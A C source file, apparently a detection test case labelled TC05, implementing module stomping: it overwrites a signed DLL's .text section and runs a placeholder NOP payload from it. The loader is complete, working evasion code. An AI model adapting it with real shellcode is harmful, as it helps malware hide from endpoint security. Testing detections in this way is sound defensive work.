#include <windows.h>
#include <stdio.h>

// Module Stomping:
// 1. Load benign DLL into our process (e.g. xpsprint.dll)
// 2. Locate its .text section
// 3. Change protection to PAGE_READWRITE
// 4. Overwrite .text with payload
// 5. Change protection to PAGE_EXECUTE_READ
// 6. Execute payload from signed/backed module memory

unsigned char payload_code[] = {
    // x64 NOP sled + marker
    0x90, 0x90, 0x90, 0x90, 0xc3
};

int main() {
    printf("[*] TC05: Module Stomping (Backed Memory Shellcode Loader)\n");

    // Load benign DLL
    HMODULE hDll = LoadLibraryA("xpsprint.dll");
    if (!hDll) {
        hDll = LoadLibraryA("amsi.dll");
    }
    if (!hDll) {
        printf("[-] Failed to load sacrificial DLL\n");
        return 1;
    }
    printf("[+] Loaded sacrificial DLL at %p\n", hDll);

    // Locate .text section
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hDll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)hDll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    PVOID text_addr = NULL;
    DWORD text_size = 0;

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            text_addr = (PVOID)((BYTE*)hDll + sec[i].VirtualAddress);
            text_size = sec[i].Misc.VirtualSize;
            break;
        }
    }

    if (!text_addr) {
        printf("[-] Could not locate .text section\n");
        return 1;
    }
    printf("[+] Located .text section at %p (Size: %lu bytes)\n", text_addr, text_size);

    // Change memory protection of signed DLL .text
    DWORD old_prot = 0;
    if (!VirtualProtect(text_addr, sizeof(payload_code), PAGE_READWRITE, &old_prot)) {
        printf("[-] VirtualProtect RW failed: %lu\n", GetLastError());
        return 1;
    }

    // Stomp (overwrite) code
    memcpy(text_addr, payload_code, sizeof(payload_code));
    printf("[+] Stomped %zu bytes of shellcode over legitimate .text\n", sizeof(payload_code));

    // Restore to RX
    DWORD temp_prot = 0;
    VirtualProtect(text_addr, sizeof(payload_code), PAGE_EXECUTE_READ, &temp_prot);

    // Execute from backed memory
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)text_addr, NULL, 0, NULL);
    if (hThread) {
        printf("[+] Executed thread inside backed module memory (TID: %lu)\n", GetThreadId(hThread));
        WaitForSingleObject(hThread, 3000);
        CloseHandle(hThread);
    }

    return 0;
}
